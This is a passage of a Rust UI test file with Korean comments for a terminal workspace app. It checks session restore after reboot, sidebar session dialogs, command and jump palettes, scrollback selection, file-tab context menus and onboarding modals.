        // 셸 내부 cd 포함 최신 cwd는 재스폰용 별도 보관으로 복원된다.
        assert_eq!(s.layout.session(pane_0a), Some(SessionId(101)));
        assert_eq!(s.layout.session(pane_0b), Some(SessionId(102)));
        assert_eq!(
            s.layout.launch(pane_0a).map(|l| l.cwd.as_slice()),
            Some(&b"/repo/old-cwd"[..])
        );
        assert_eq!(s.layout.respawn_cwd(pane_0a), Some(&b"/repo/b"[..]));
        assert_eq!(s.layout.respawn_cwd(pane_0b), None);
        // (6) 파일/에디터 탭 경로·커서 줄/열·미리보기/편집 모드 복원 (탭 활성화 전 디스크 상태)
        assert_eq!(s.layout.file(file_pane), Some(tmp_file.as_path()));
        assert_eq!(
            s.layout.file_state(file_pane),
            Some(SavedFileState {
                line: 3,
                column: 4,
                preview: false,
            })
        );
        // (7) 우측 패널 열림/접힘·활성 탭·너비
        assert!(!s.layout.panel_collapsed);
        assert!(s.diff.read(cx).is_visible());
        assert_eq!(s.diff.read(cx).active_tab(), PanelTab::Search);
        assert!((s.layout.panel_width - 340.0).abs() < f32::EPSILON);
        // (8) 원격 호스트 배정
        assert_eq!(s.layout.host(remote_pane), &remote_host);
    });

    // 파일 탭(탭 1)을 활성화해 실제로 에디터 뷰가 로드될 때도 편집 모드(preview=false)와 커서(3, 4)가 유지되는지 검증
    cx.update(|_, cx| {
        restored.update(cx, |s, cx| {
            s.change(true, cx, |l| l.activate(1));
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = restored.read(cx);
        assert_eq!(s.is_file_preview(file_pane), Some(false));
        assert_eq!(
            s.layout.file_state(file_pane),
            Some(SavedFileState {
                line: 3,
                column: 4,
                preview: false,
            })
        );
    });

    // === 시나리오 B: PC 재부팅 후 죽은 세션(SessionId(101))이 새 세션(SessionId(201))으로 자동 재개되고
    // 이전 세션의 콜드 스크롤백 + 화면이 새 세션 위쪽 히스토리로 보존되는지 검증 ===
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let reader = ours.try_clone().unwrap();
    let writer = pane::Writer::spawn(ours).unwrap();
    let row = |text: &str| -> Vec<Cell> {
        text.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    };
    let cold_ops = vec![
        Op::Reset { cols: 10, lines: 2 },
        Op::Line {
            line: 0,
            cells: row("reboot-scr"),
        },
    ];
    let cold = Cold {
        screen: cold_ops,
        history: vec![row("reboot-hist")],
    };
    cx.update(|_, cx| {
        restored.update(cx, |s, cx| {
            s.change(true, cx, |l| l.activate(0));
            s.live
                .entry(pane_0a)
                .or_insert_with(|| Live::new(Task::ready(())));
            let next = s.settled(
                pane_0a,
                Ok(Got::Live {
                    session: SessionId(201),
                    linked: Ok(pane::Linked {
                        reader,
                        writer,
                        instance: 2,
                        launch: None,
                        features: krill_proto::input::FEAT_INPUT,
                        search: false,
                    }),
                    prior_cold: Some((SessionId(101), cold)),
                }),
                cx,
            );
            assert!(matches!(next, Next::Read(_)));
            assert_eq!(s.layout.session(pane_0a), Some(SessionId(201)));

            // 새 세션의 첫 라이브 화면 프레임 도착
            let frames = encode_update(
                Revision(1),
                Seq(1),
                vec![
                    Op::Reset { cols: 10, lines: 2 },
                    Op::Line {
                        line: 0,
                        cells: row("fresh-sh$"),
                    },
                ],
            )
            .unwrap();
            for frame in frames {
                let (k, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
                assert!(s.on_frame(pane_0a, k, &body, cx));
            }
            let live_pane = &mut s.live.get_mut(&pane_0a).expect("live pane").pane;
            assert!(!live_pane.is_cold());
            assert_eq!(live_pane.shown().rows[0], row("fresh-sh$"));

            // 위로 2행 스크롤하면 재부팅 전 세션의 콜드 스크롤백("reboot-hist")과 콜드 화면("reboot-scr")이 보존되어 보인다.
            assert!(live_pane.scroll(2));
            assert_eq!(
                live_pane.shown().rows,
                vec![row("reboot-hist"), row("reboot-scr")]
            );
        });
    });

    std::fs::remove_file(&tmp_file).ok();
}

/// OWE-854: 데몬에 닿지 않으면 '세션 종료…'는 확인 없이 알림만 남긴다.
#[gpui::test]
fn close_sidebar_session_without_target_sets_notice(cx: &mut TestAppContext) {
    cx.update(gpui_component::init);
    let view = cx.new(|cx| Shell::new(None, cx));
    view.update(cx, |s, cx| {
        s.request_close_sidebar_session(
            krill_app_core::hosts::HostId::Local,
            krill_proto::SessionId(7),
            cx,
        );
    });
    cx.run_until_parked();
    assert_eq!(
        view.read_with(cx, |s, _| s.notice.clone()),
        Some(
            krill_app_core::i18n::catalog::shell::DAEMON_FAILED
                .get()
                .to_owned()
        )
    );
}

/// OWE-854: 사이드바 '세션 종료…' 확인 대화상자는 `KILL_TITLE_NAMED`로 세션 이름을 쓰고, 없으면 '세션 N'으로 폴백한다.
#[gpui::test]
fn confirm_close_sidebar_session_uses_session_name_or_fallback(cx: &mut TestAppContext) {
    use krill_app_core::i18n::catalog::resources as rtext;
    struct Fixed;
    impl sidebar::Source for Fixed {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: krill_proto::SessionId(2),
                    status: krill_proto::control::AgentStatus {
                        agent: "codex".into(),
                        ..krill_proto::control::AgentStatus::UNKNOWN
                    },
                    worktree: Some("/repo/wt".into()),
                    cwd: Some("/repo/wt".into()),
                    account: None,
                }],
                trees: [("/repo".into(), vec!["/repo/wt".into()])].into(),
            })
        }
    }
    let (view, cx) = open(cx, state_path("confirm-close-sidebar-session"));
    view.update(cx, |s, cx| {
        s.paths = Some(Paths {
            socket: PathBuf::new(),
            holder: PathBuf::new(),
            krilld: PathBuf::new(),
        });
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(std::sync::Arc::new(Fixed), cx);
        });
    });
    cx.run_until_parked();

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.confirm_close_sidebar_session(
                &krill_app_core::hosts::HostId::Local,
                krill_proto::SessionId(2),
                window,
                cx,
            );
        });
    });
    let (title, _) = cx.pending_prompt().expect("named session kill prompt");
    assert_eq!(title, rtext::KILL_TITLE_NAMED.format(&[("name", "codex")]));
    cx.simulate_prompt_answer(rtext::CANCEL.get());

    // 스냅샷에 없는 세션은 '세션 N'으로 폴백한다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.confirm_close_sidebar_session(
                &krill_app_core::hosts::HostId::Local,
                krill_proto::SessionId(99),
                window,
                cx,
            );
        });
    });
    let (fallback_title, _) = cx.pending_prompt().expect("fallback session kill prompt");
    let fallback_name = format!("{} 99", rtext::SESSION.get());
    assert_eq!(
        fallback_title,
        rtext::KILL_TITLE_NAMED.format(&[("name", &fallback_name)])
    );
    cx.simulate_prompt_answer(rtext::CANCEL.get());
}

/// OWE-854: 붙은 칸이 없는 세션의 '이어하기…'는 새 탭에 붙이고, 창이 없어 모달을 못 열면 알림을 남긴다.
#[gpui::test]
fn continue_sidebar_session_attaches_detached_session(cx: &mut TestAppContext) {
    cx.update(gpui_component::init);
    let view = cx.new(|cx| Shell::new(None, cx));
    view.update(cx, |s, cx| {
        s.continue_sidebar_session(
            &krill_app_core::hosts::HostId::Local,
            krill_proto::SessionId(77),
            cx,
        );
    });
    cx.run_until_parked();
    let (session, notice) = view.read_with(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        (s.layout.session(pane), s.notice.clone())
    });
    assert_eq!(session, Some(krill_proto::SessionId(77)));
    assert_eq!(
        notice,
        Some(
            krill_app_core::i18n::catalog::shell::SIDEBAR_NO_WINDOW
                .get()
                .to_owned()
        )
    );
}

/// OWE-865: ⇧⌘P 명령 팔레트는 액션부터 보여주고, ⌘1로 첫 행(빠른 액션)을 바로 실행한다.
#[gpui::test]
fn command_palette_digit_runs_settings_action(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::control::{AgentState, AgentStatus};

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let snapshot = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(5),
            status: AgentStatus {
                state: AgentState::Working,
                agent: "claude".into(),
                ..AgentStatus::UNKNOWN
            },
            worktree: Some("/repo/main".into()),
            cwd: None,
            account: None,
        }],
        trees: [("/repo".into(), vec!["/repo/main".into()])].into(),
    };
    let (view, cx) = open(cx, state_path("cmd-palette"));
    // 볼트 실제 데몬을 타지 않게 빈 결과 목을 단다(테스트 머신의 실제 볼트에 좌우되지 않는다).
    let call: krill_app_core::agent_history::Call = std::sync::Arc::new(move |r| {
        use krill_proto::agent_history::{Action, Response, SearchSnapshot, Snapshot};
        use krill_proto::control::{Reply, Request};
        Ok(Reply::AgentHistory(match r {
            Request::AgentHistory(Action::Scan) => Response::Scanned(Snapshot {
                entries: Vec::new(),
                truncated: false,
                skipped: false,
            }),
            Request::AgentHistory(Action::Search(_)) => Response::Searched(SearchSnapshot {
                hits: Vec::new(),
                truncated: false,
                skipped: false,
            }),
            _ => unreachable!(),
        }))
    });
    cx.update(|_, cx| {
        let history = view.read(cx).history.clone();
        history.update(cx, |h, _| h.set_call(call));
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |s, cx| {
            s.connect_source(std::sync::Arc::new(Memory(snapshot)), cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_none()));

    cx.simulate_keystrokes("cmd-shift-p");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_some()));
    assert_eq!(
        cx.update(|_, cx| view.read(cx).jump.as_ref().unwrap().0.read(cx).mode()),
        krill_app_core::jump::Mode::Commands
    );

    // 현재 언어의 설정 열기 액션으로 거르면 1행만 남는다.
    cx.simulate_input(krill_app_core::i18n::catalog::jump::ACT_OPEN_SETTINGS.get());
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).jump.as_ref().unwrap().0.read(cx).row_count()),
        1
    );

    // ⌘1 즉시 실행: 팔레트가 닫히고 설정 페이지가 열린다(탭은 그대로).
    let tabs_before = layout_of(&view, cx).tabs().len();
    cx.simulate_keystrokes("cmd-1");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_none()));
    assert!(cx.update(|_, cx| view.read(cx).settings().is_some()));
    assert_eq!(layout_of(&view, cx).tabs().len(), tabs_before);
}

/// OWE-865 / Focus-UX: ⌘J 팔레트에서 세션 없는 워크트리를 Enter로 열면
/// 원치 않는 셸 PTY를 자동 스폰하지 않고 해당 워크스페이스의 빈 화면으로 진입하며,
/// 이어서 ⌘T를 누르면 그 워크스페이스에 새 탭을 만든다.
#[gpui::test]
fn jump_palette_opens_sessionless_worktree_in_new_tab(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::control::{AgentState, AgentStatus};

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let session = |id, tree: &str| sidebar::Session {
        id: SessionId(id),
        status: AgentStatus {
            state: AgentState::Working,
            agent: "claude".into(),
            ..AgentStatus::UNKNOWN
        },
        worktree: Some(tree.into()),
        cwd: None,
        account: None,
    };
    let snapshot = sidebar::Snapshot {
        sessions: vec![session(5, "/repo/main")],
        trees: [(
            "/repo".into(),
            vec!["/repo/empty".into(), "/repo/main".into()],
        )]
        .into(),
    };
    let (view, cx) = open(cx, state_path("jump-worktree"));
    cx.update(|_, cx| {
        let history = view.read(cx).history.clone();
        history.update(cx, |h, _| {
            h.set_call(std::sync::Arc::new(|r| {
                use krill_proto::agent_history::{Action, Response, SearchSnapshot, Snapshot};
                use krill_proto::control::{Reply, Request};
                Ok(Reply::AgentHistory(match r {
                    Request::AgentHistory(Action::Scan) => Response::Scanned(Snapshot {
                        entries: Vec::new(),
                        truncated: false,
                        skipped: false,
                    }),
                    Request::AgentHistory(Action::Search(_)) => {
                        Response::Searched(SearchSnapshot {
                            hits: Vec::new(),
                            truncated: false,
                            skipped: false,
                        })
                    }
                    _ => unreachable!(),
                }))
            }));
        });
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |s, cx| {
            s.connect_source(std::sync::Arc::new(Memory(snapshot)), cx);
        });
    });
    cx.run_until_parked();

    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_some()));

    cx.simulate_input("empty");
    cx.run_until_parked();
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();

    assert!(cx.update(|_, cx| view.read(cx).jump.is_none()));
    let layout = layout_of(&view, cx);
    assert_eq!(layout.tabs().len(), 1);
    assert_eq!(layout.focused(), None);
    view.read_with(cx, |s, cx| {
        assert_eq!(
            s.active_project_workspace_opt(cx).map(|w| w.folder),
            Some(PathBuf::from("/repo/empty"))
        );
    });

    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();

    let layout = layout_of(&view, cx);
    assert_eq!(layout.tabs().len(), 2);
    let pane = layout.active_tab().focused;
    let cwd = layout
        .launch(pane)
        .map(|c| c.cwd.clone())
        .unwrap_or_default();
    assert_eq!(cwd, b"/repo/empty");
}

/// OWE-862: ⌘J·⌘P·⇧⌘P는 단일 모달이라 뒤에 연 것이 앞의 것을 닫는다.
#[gpui::test]
fn jump_and_quick_open_are_mutually_exclusive(cx: &mut TestAppContext) {
    use std::fs;
    let dir = std::env::temp_dir().join(format!("mk-shell-mutex-{}", std::process::id()));
    fs::remove_dir_all(&dir).ok();
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join("a.rs"), "fn a() {}\n").unwrap();
    let (view, cx) = open(cx, state_path("palette-mutex"));
    view.update(cx, |s, cx| {
        s.new_folder_tab_on(s.launch_host.clone(), &dir, Program::Login, cx);
    });
    cx.run_until_parked();

    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_some()));
    assert!(cx.update(|_, cx| view.read(cx).quick_open_palette().is_none()));

    // ⌘P 스캔이 끝나면 Jump는 닫히고 파일 팔레트만 남는다(파일 모드).
    cx.simulate_keystrokes("cmd-p");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).quick_open_palette().is_some()));
    assert!(cx.update(|_, cx| view.read(cx).jump.is_none()));
    assert_eq!(
        cx.update(|_, cx| { view.read(cx).quick_open_palette().unwrap().read(cx).mode() }),
        krill_app_core::jump::Mode::Files
    );

    // ⌘J를 다시 열면 파일 팔레트가 닫힌다.
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).jump.is_some()));
    assert!(cx.update(|_, cx| view.read(cx).quick_open_palette().is_none()));
    fs::remove_dir_all(&dir).ok();
}

/// OWE-873: 스크롤 중이면 스크롤바·맨 아래로 배지가 보이고, 배지를 누르면 바닥으로 돌아간다.
#[gpui::test]
fn scrolled_terminal_shows_scrollbar_and_bottom_badge(cx: &mut TestAppContext) {
    use krill_proto::control::Cold;
    use krill_proto::screen::{Cell, Op};
    use std::os::unix::net::UnixStream;

    fn row(text: &str) -> Vec<Cell> {
        text.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    }

    let (view, cx) = open(cx, state_path("scroll-chrome"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            s.live
                .get_mut(&pane)
                .unwrap()
                .pane
                .show_cold(
                    krill_proto::SessionId(3),
                    Cold {
                        screen: vec![Op::Reset { cols: 10, lines: 3 }],
                        history: vec![row("h0"), row("h1")],
                    },
                )
                .unwrap();
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("scrollbar").is_none());
    assert!(cx.debug_bounds("scroll-to-bottom").is_none());

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(s.live.get_mut(&pane).unwrap().pane.scroll(1));
            cx.notify();
        });
    });
    cx.run_until_parked();
    let badge = cx
        .debug_bounds("scroll-to-bottom")
        .expect("badge while scrolled");
    assert!(cx.debug_bounds("scrollbar-thumb").is_some());

    // 배지를 누르면 바닥으로 돌아가고 배지·막대가 사라진다.
    cx.simulate_click(badge.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("scroll-to-bottom").is_none());
    assert!(cx.debug_bounds("scrollbar").is_none());
    let offset = cx.update(|_, cx| view.read(cx).live.get(&pane).unwrap().pane.scroll_offset());
    assert_eq!(offset, 0);
}

/// 액터진 제보: 끌어 선택하다 휠로 위로 올려도 선택이 풀리지 않고, 화면 밖 스크롤백까지
/// 이어 복사한다(Orca/xterm.js처럼 버퍼 기준 줄).
#[gpui::test]
fn wheel_scroll_keeps_drag_selection_across_scrollback(cx: &mut TestAppContext) {
    use gpui::{ScrollDelta, ScrollWheelEvent, TouchPhase};
    use krill_proto::control::Cold;
    use krill_proto::screen::{Cell, Op};
    use std::os::unix::net::UnixStream;

    fn row(text: &str) -> Vec<Cell> {
        text.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    }

    let (view, cx) = open(cx, state_path("selection-wheel"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            s.live
                .get_mut(&pane)
                .unwrap()
                .pane
                .show_cold(
                    krill_proto::SessionId(3),
                    Cold {
                        screen: vec![
                            Op::Reset { cols: 10, lines: 2 },
                            Op::Line {
                                line: 0,
                                cells: row("top"),
                            },
                            Op::Line {
                                line: 1,
                                cells: row("end"),
                            },
                        ],
                        history: vec![row("old"), row("mid")],
                    },
                )
                .unwrap();
            cx.notify();
        });
    });
    cx.run_until_parked();
    let (bounds, cell) = cx.update(|_, cx| view.read(cx).live[&pane].painted.get());
    let at = |col: f32, line: f32| {
        point(
            bounds.origin.x + cell.width * (col + 0.5),
            bounds.origin.y + cell.height * (line + 0.5),
        )
    };
    let none = Modifiers::default();
    cx.simulate_mouse_down(at(2., 1.), MouseButton::Left, none);
    cx.simulate_mouse_move(at(0., 0.), MouseButton::Left, none);
    // 끄는 중에 휠로 2행 올린다.
    cx.simulate_event(ScrollWheelEvent {
        position: at(0., 0.),
        delta: ScrollDelta::Lines(point(0., 2.)),
        modifiers: none,
        touch_phase: TouchPhase::Moved,
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        let live = &view.read(cx).live[&pane];
        assert_eq!(live.pane.scroll_offset(), 2);
        assert!(live.selection.is_some(), "휠 스크롤은 선택을 지우지 않는다");
    });
    // 올라간 화면 맨 위 "old"의 1열까지 끌고 놓는다.
    cx.simulate_mouse_move(at(1., 0.), MouseButton::Left, none);
    cx.simulate_mouse_up(at(1., 0.), MouseButton::Left, none);
    cx.simulate_keystrokes("cmd-c");
    let clip = |cx: &mut VisualTestContext| cx.read_from_clipboard().and_then(|c| c.text());
    assert_eq!(clip(cx).as_deref(), Some("ld\nmid\ntop\nend"));

    // 바닥으로 내려와도 선택은 남고, 보이는 부분만 칠한다.
    cx.simulate_event(ScrollWheelEvent {
        position: at(0., 0.),
        delta: ScrollDelta::Lines(point(0., -2.)),
        modifiers: none,
        touch_phase: TouchPhase::Moved,
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        let live = &view.read(cx).live[&pane];
        assert_eq!(live.pane.scroll_offset(), 0);
        let shown = live.shown_selection().expect("visible part");
        assert_eq!(shown.anchor, select::Point { line: 0, column: 0 });
        assert_eq!(shown.head, select::Point { line: 1, column: 2 });
    });
    cx.write_to_clipboard(gpui::ClipboardItem::new_string(String::new()));
    cx.simulate_keystrokes("cmd-c");
    assert_eq!(clip(cx).as_deref(), Some("ld\nmid\ntop\nend"));
}

/// OWE-874-5: 파일 탭 우클릭 메뉴에 절대·상대 경로 복사, Finder 보기가 있고 세션 탭에는 없다.
#[gpui::test]
fn file_tab_context_menu_copies_paths(cx: &mut TestAppContext) {
    use krill_proto::control::Create;
    use std::os::unix::ffi::OsStrExt as _;

    let dir = std::env::temp_dir().join(format!("mk-file-tab-menu-{}", std::process::id()));
    std::fs::remove_dir_all(&dir).ok();
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("note.txt");
    std::fs::write(&file, "hi\n").unwrap();

    let (view, cx) = open(cx, state_path("file-tab-menu"));
    // 파일을 열기 전에 작업 폴더를 정해 두 탭이 같은 워크스페이스에 속하게 한다.
    // 상대 경로는 파일 이름이 되고 메뉴를 다시 열 때도 탭 위치가 유지된다.
    view.update(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_launch(
            pane,
            Create {
                account: None,
                program: Program::Login,
                cwd: dir.as_os_str().as_bytes().to_vec(),
                cols: 80,
                rows: 24,
            },
        );
    });
    view.update(cx, |s, cx| s.open_file(file.clone(), cx));
    cx.run_until_parked();
    view.update(cx, |s, cx| assert_eq!(s.workspace_tabs(cx), vec![0, 1]));
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 2);
    let idx = l
        .tabs()
        .iter()
        .position(|t| l.file(t.focused).is_some())
        .expect("file tab");
    assert_eq!(idx, 1, "새 파일은 두 번째 탭에 열린다");

    // 파일 탭을 우클릭하면 경로 메뉴가 보인다.
    let tab = cx
        .debug_bounds("session-tab-1")
        .expect("file tab bounds")
        .center();
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_some());
    assert!(cx.debug_bounds("tab-menu-copy-path").is_some());
    assert!(cx.debug_bounds("tab-menu-copy-relative-path").is_some());
    assert!(cx.debug_bounds("tab-menu-reveal-finder").is_some());

    // 절대 경로 복사를 누르면 클립보드에 절대 경로가 들어간다.
    let copy = cx
        .debug_bounds("tab-menu-copy-path")
        .expect("copy path")
        .center();
    cx.simulate_click(copy, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_none());
    let clip = cx.read_from_clipboard().and_then(|c| c.text());
    assert_eq!(clip.as_deref(), Some(file.display().to_string().as_str()));

    // 상대 경로 복사를 누르면 작업 폴더 기준 상대 경로가 들어간다.
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    let copy_rel = cx
        .debug_bounds("tab-menu-copy-relative-path")
        .expect("copy relative path")
        .center();
    cx.simulate_click(copy_rel, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_none());
    let clip = cx.read_from_clipboard().and_then(|c| c.text());
    assert_eq!(clip.as_deref(), Some("note.txt"));

    // 세션 탭(0) 메뉴에는 경로 항목이 없다.
    let tab0 = cx
        .debug_bounds("session-tab-0")
        .expect("session tab")
        .center();
    cx.simulate_mouse_down(tab0, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_some());
    assert!(cx.debug_bounds("tab-menu-copy-path").is_none());
    assert!(cx.debug_bounds("tab-menu-copy-relative-path").is_none());
    assert!(cx.debug_bounds("tab-menu-reveal-finder").is_none());
    let backdrop = cx
        .debug_bounds("tab-context-menu-backdrop")
        .expect("backdrop")
        .center();
    cx.simulate_mouse_down(backdrop, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_none());

    std::fs::remove_dir_all(&dir).ok();
}

/// 앱 메뉴의 연결 진입점은 머신 추가 화면으로 이동하며 터미널 칸을 보존한다.
#[gpui::test]
fn pairing_opens_machines_invite_page(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("remote-krill-settings"));
    let panes = layout_of(&view, cx).visible();
    cx.run_until_parked();
    cx.update(|_, cx| krill_app_core::link_ui::open_pairing(cx));
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1);
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(cx.debug_bounds("link-pairing-modal").is_none());
    assert!(cx.debug_bounds("link-client-input-link").is_some());
    assert!(cx.debug_bounds("link-server-panel").is_some());
    cx.update(|_, cx| {
        let settings = view.read(cx).settings().unwrap();
        assert_eq!(
            settings.read(cx).tab(),
            krill_app_core::settings::AdminTab::Machines
        );
    });
    cx.update(|_, cx| krill_app_core::link_ui::open_pairing(cx));
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1);
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_none());
    assert_eq!(layout_of(&view, cx).visible(), panes);
    // ⌘W도 설정만 닫고 기존 터미널 칸을 남긴다.
    cx.update(|_, cx| krill_app_core::link_ui::open_pairing(cx));
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_none());
    assert_eq!(layout_of(&view, cx).visible(), panes);
    assert_eq!(cx.windows().len(), 1);
}

/// OWE-903: 온보딩 점검은 별도 OS 창 대신 메인 창 안 모달로 뜨고, Esc로 닫힌다.
#[gpui::test]
fn owe903_onboarding_checks_open_as_in_window_modal(cx: &mut TestAppContext) {
    let (_view, cx) = open(cx, state_path("owe903-onboarding"));
    cx.run_until_parked();
    let root = std::env::temp_dir().join(format!("mk-owe903-onboarding-{}", std::process::id()));
    std::fs::remove_dir_all(&root).ok();
    std::fs::create_dir_all(&root).unwrap();
    let env = krill_app_core::onboarding::Env {
        shell: "/bin/sh".into(),
        krill: root.join("krill"),
        state: root.join("state"),
        default_state: Some(krill_proto::daemon::state_dir_in(&root.join("home"))),
        home: root.clone(),
        state_overridden: true,
    };
    cx.update(|_, cx| krill_app_core::onboarding::open_checks(&env, cx));
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1, "no separate onboarding window");
    assert!(cx.debug_bounds("onboarding-wizard").is_some());
    assert!(cx.debug_bounds("wizard-header").is_some());
    // Esc = 모달만 닫고 메인 창은 남는다.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("onboarding-wizard").is_none());
    assert_eq!(cx.windows().len(), 1);
    std::fs::remove_dir_all(&root).ok();
}

/// OWE-903·OWE-904 회귀: 첫 실행처럼 `Shell` 업데이트 안에서 `offer`를 불러도(`main.rs` 경로)
/// 재진입 panic이 나지 않고, 모달도 별도 창도 열지 않는다.
#[gpui::test]
fn owe903_first_run_offer_inside_shell_update_does_not_panic(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("owe903-offer"));
    cx.run_until_parked();
    let root = std::env::temp_dir().join(format!("mk-owe903-offer-{}", std::process::id()));
    std::fs::remove_dir_all(&root).ok();
    std::fs::create_dir_all(&root).unwrap();
    let env = krill_app_core::onboarding::Env {
        shell: "/bin/sh".into(),
        krill: root.join("krill"),
        state: root.join("state"),
        default_state: Some(krill_proto::daemon::state_dir_in(&root.join("home"))),
        home: root.clone(),
        state_overridden: true,
    };
    cx.update(|_, cx| {
        view.update(cx, |_, cx| {
            krill_app_core::onboarding::offer(env.clone(), cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1, "no separate onboarding window");
    assert!(
        cx.debug_bounds("onboarding-wizard").is_none(),
        "no first-run modal"
    );
    std::fs::remove_dir_all(&root).ok();
}

fn first_run_env(name: &str) -> (std::path::PathBuf, krill_app_core::onboarding::Env) {
    let root = std::env::temp_dir().join(format!("mk-{name}-{}", std::process::id()));
    std::fs::remove_dir_all(&root).ok();
    std::fs::create_dir_all(&root).unwrap();
    let env = krill_app_core::onboarding::Env {
        shell: "/bin/sh".into(),
        krill: root.join("krill"),
        state: root.join("state"),
        default_state: Some(krill_proto::daemon::state_dir_in(&root.join("home"))),
        home: root.clone(),
        state_overridden: true,
    };
    (root, env)
}

/// 첫 실행 빈 화면에는 환영 패널이 보이고, 닫으면 한 줄 문구로 돌아간다.
#[gpui::test]
fn first_run_empty_workspace_shows_welcome_panel_until_dismissed(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("welcome-dismiss"));
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert!(cx.debug_bounds("empty-welcome").is_none());

    let (root, env) = first_run_env("welcome-dismiss");
    cx.update(|_, cx| krill_app_core::onboarding::offer(env, cx));
    cx.run_until_parked();
    let panel = cx.debug_bounds("empty-welcome").expect("welcome panel");
    assert!(cx.debug_bounds("empty-tagline").is_none());
    for row in [
        "empty-welcome-alive",
        "empty-welcome-jump-open",
        "empty-welcome-remote-open",
        "empty-welcome-mobile-open",
        "empty-welcome-cli",
    ] {
        assert!(cx.debug_bounds(row).is_some(), "{row}");
    }
    let shortcuts = cx.debug_bounds("empty-new-terminal").expect("shortcut row");
    assert!(panel.bottom() <= shortcuts.top());

    let dismiss = cx.debug_bounds("empty-welcome-dismiss").unwrap();
    cx.simulate_click(dismiss.center(), gpui::Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("empty-welcome").is_none());
    assert!(cx.debug_bounds("empty-tagline").is_some());
    std::fs::remove_dir_all(&root).ok();
}

/// 첫 탭을 열면 환영 패널은 끝난 것으로 기록되어, 탭을 다 닫아도 다시 나오지 않는다.
#[gpui::test]
fn first_tab_retires_welcome_panel(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("welcome-first-tab"));
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    let (root, env) = first_run_env("welcome-first-tab");
